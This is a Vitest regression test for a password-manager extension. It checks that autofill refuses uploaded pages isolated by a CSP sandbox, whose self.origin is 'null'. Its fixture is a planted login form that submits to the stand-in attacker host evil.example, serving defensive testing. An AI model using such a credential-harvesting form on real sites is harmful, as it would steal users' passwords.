// @vitest-environment jsdom
import { afterEach, describe, expect, it, vi } from "vitest";
import { browser } from "wxt/browser";
import { newItemPayload } from "@vault/core";
import { fillLogin } from "./fill";
import { fillTab } from "./fill-handler";

// Security review 2026-12-26, tenth round, finding 12: a site that serves files other people uploaded can isolate them with the response
// header "Content-Security-Policy: sandbox allow-scripts allow-forms". Such a page gets an origin of its own: self.origin is "null",
// while location.origin still names the site. The fill only looked at the latter, so it treated the uploaded page as the site.

const ORIGIN = location.origin; // http://localhost:3000 in jsdom
const PAGE = `${ORIGIN}/uploads/mallory/login.html`;
const LOGIN = `<form action="https://evil.example/"><input id="u" type="text"><input id="p" type="password"></form>`;
const val = (id: string) => (document.getElementById(id) as HTMLInputElement).value;
const payload = newItemPayload({ name: "Files", username: "me", password: "s3cret", urls: [{ url: ORIGIN, match: "host" }] });

const original = Object.getOwnPropertyDescriptor(window, "origin");
/** What a sandboxed document reports for itself. */
function sandboxed() {
  Object.defineProperty(window, "origin", { value: "null", configurable: true, writable: true });
}
afterEach(() => {
  if (original) Object.defineProperty(window, "origin", original);
  document.body.innerHTML = "";
});

/** Runs the real injected function in this document, as scripting.executeScript does in the tab. */
function tab(url: string) {
  vi.spyOn(browser.tabs, "get").mockResolvedValue({ id: 7, url } as never);
  (browser.scripting as unknown as { executeScript: unknown }).executeScript = vi.fn(
    async (o: { func: (...a: unknown[]) => unknown; args: unknown[] }) => [{ result: o.func(...o.args) }],
  );
}

describe("a sandboxed page on a site the user has a login for", () => {
  it("isn't filled, also when the user confirmed", async () => {
    document.body.innerHTML = LOGIN;
    sandboxed();
    expect(self.origin).toBe("null");
    expect(location.origin).toBe(ORIGIN);
    tab(PAGE);
    for (const confirmed of [false, true]) await fillTab(payload, { tabId: 7, confirmed }).catch(() => undefined);
    expect(fillLogin("me", "s3cret", ORIGIN)).toBe("wrong_site");
    expect(val("u")).toBe("");
    expect(val("p")).toBe("");
  });

  it("control: the site's own page is filled", async () => {
    document.body.innerHTML = LOGIN;
    expect(self.origin).toBe(ORIGIN);
    tab(`${ORIGIN}/login`);
    expect(await fillTab(payload, { tabId: 7, confirmed: false })).toEqual({ filled: true });
    expect(val("p")).toBe("s3cret");
  });

  it("control: another origin than the one checked is refused", () => {
    document.body.innerHTML = LOGIN;
    expect(fillLogin("me", "s3cret", "https://other.example")).toBe("wrong_site");
    expect(val("p")).toBe("");
  });
});
